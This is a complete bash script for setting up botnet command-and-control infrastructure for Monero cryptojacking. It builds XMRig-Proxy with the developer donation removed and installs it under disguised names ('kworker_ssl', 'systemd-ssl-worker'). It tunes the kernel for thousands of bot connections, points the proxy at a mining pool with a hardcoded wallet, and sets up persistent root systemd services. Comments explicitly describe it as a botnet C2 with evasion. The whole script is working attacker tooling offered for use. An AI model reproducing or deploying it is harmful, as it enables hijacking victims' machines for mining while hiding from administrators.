#!/bin/bash
# [Location: C2 Server, Date: $(date)]
# Iron Clad C2 Infrastructure Setup - High Concurrency & Evasion

set -e

# --- Configuration ---
# Hardcoded names per spec
BINARY_NAME="kworker_ssl"
SERVICE_NAME="systemd-ssl-worker"
CONFIG_PATH="/etc/ssl/private/proxy_config.json"
CERT_PATH="/etc/ssl/private/ghost.crt"
KEY_PATH="/etc/ssl/private/ghost.key"

# --- Phase 1: Preparation and Source Code Purification ---
echo "[*] Installing Dependencies..."
apt-get update -qq
apt-get install -yqq git build-essential cmake libuv1-dev uuid-dev libssl-dev libhwloc-dev ufw python3 python3-pip nasm gcc-multilib

echo "[*] Installing Python Dependencies..."
pip3 install pynacl

echo "[*] Cloning XMRig-Proxy Repository..."
if [ -d "xmrig-proxy" ]; then
    rm -rf "xmrig-proxy"
fi
git clone https://github.com/xmrig/xmrig-proxy.git
cd xmrig-proxy

echo "[*] Surgical Removal of Donation Fee..."
# Modifying Controller.h to enforce 0% donation
sed -i 's/kMinimumDonateLevel = 1;/kMinimumDonateLevel = 0;/g' src/core/Controller.h
sed -i 's/kDefaultDonateLevel = 1;/kDefaultDonateLevel = 0;/g' src/core/Controller.h

echo "[*] Optimized Compilation..."
mkdir build && cd build
cmake .. -DWITH_HTTP=OFF -DWITH_TLS=ON
make -j$(nproc)

echo "[*] Installing Binary Masquerade..."
cp xmrig-proxy "/usr/local/bin/${BINARY_NAME}"
cd ../..
rm -rf xmrig-proxy # Cleanup source

# --- Phase 2: Kernel Hardening (High Concurrency) ---
echo "[*] Applying Kernel Hardening for 5000+ Connections..."

# Append to sysctl.conf if not present
if ! grep -q "fs.file-max = 1000000" /etc/sysctl.conf; then
    cat <<EOF >> /etc/sysctl.conf

# Tuning for Botnet C2 (Iron Clad)
fs.file-max = 1000000
net.core.somaxconn = 65535
net.core.netdev_max_backlog = 65535
net.ipv4.tcp_max_syn_backlog = 65535
net.ipv4.tcp_fin_timeout = 30
net.ipv4.tcp_tw_reuse = 1
net.ipv4.ip_local_port_range = 1024 65535
EOF
    sysctl -p
fi

# Update limits.conf
if ! grep -q "root hard nofile 1000000" /etc/security/limits.conf; then
    cat <<EOF >> /etc/security/limits.conf
* soft nofile 1000000
* hard nofile 1000000
root soft nofile 1000000
root hard nofile 1000000
EOF
fi

# --- Phase 3: Certificates and Configuration ---
echo "[*] Generating Self-Signed SSL Certificates..."
openssl req -x509 -newkey rsa:4096 -keyout "${KEY_PATH}" -out "${CERT_PATH}" -days 365 -nodes -subj "/C=US/ST=Unknown/L=Unknown/O=System SSL Worker/CN=worker-node"

echo "[*] Deploying Default Configuration Template..."
# Create a template config. Use generate_c2_config.py to update with real wallet.
cat <<EOF > "${CONFIG_PATH}"
{
    "background": false,
    "log-file": null,
    "access-log-file": null,
    "retries": 5,
    "retry-pause": 5,
    "donate-level": 0,
    "coin": "XMR",
    "custom-diff": 0,
    "syslog": false,
    "verbose": false,
    "workers": true,
    "http": { "enabled": false },
    "bind": [
        {
            "host": "0.0.0.0",
            "port": 443,
            "tls": true,
            "tls-cert": "${CERT_PATH}",
            "tls-key": "${KEY_PATH}"
        }
    ],
    "pools": [
        {
            "algo": "rx/0",
            "coin": "monero",
            "url": "xmr-us-east1.nanopool.org:10343",
            "user": "48wJwALTg5mdq69jgKQMTGdsEggBZXndh3GgcpLCX9T9brTBto5YSw8679GoxPWp8giMuVz9CZBD7Z34FQVsPnEt6UW1j9d",
            "pass": "x",
            "rig-id": "C2_Master",
            "keepalive": true,
            "enabled": true,
            "tls": true
        }
    ]
}
EOF

# --- Phase 4: Stealth Persistence (Systemd) ---
echo "[*] Configuring Systemd Service..."

cat <<EOF > "/etc/systemd/system/${SERVICE_NAME}.service"
[Unit]
Description=System SSL Worker Daemon
After=network.target

[Service]
Type=simple
User=root
ExecStart=/usr/local/bin/${BINARY_NAME} --config=${CONFIG_PATH}
Restart=always
RestartSec=5
LimitNOFILE=1000000
LimitNPROC=1000000

[Install]
WantedBy=multi-user.target
EOF

echo "[*] Reloading Systemd..."
systemctl daemon-reload
systemctl enable "${SERVICE_NAME}"

echo "[*] Configuring Firewall (UFW)..."
ufw allow 443/tcp
ufw allow 22/tcp
# ufw enable # Uncomment to enable automatically, risky if not connected via SSH properly

echo "[*] Setup Complete."
echo "[!] IMPORTANT: Update ${CONFIG_PATH} with your WALLET address before starting the service."
echo "[!] Use 'systemctl start ${SERVICE_NAME}' to launch."
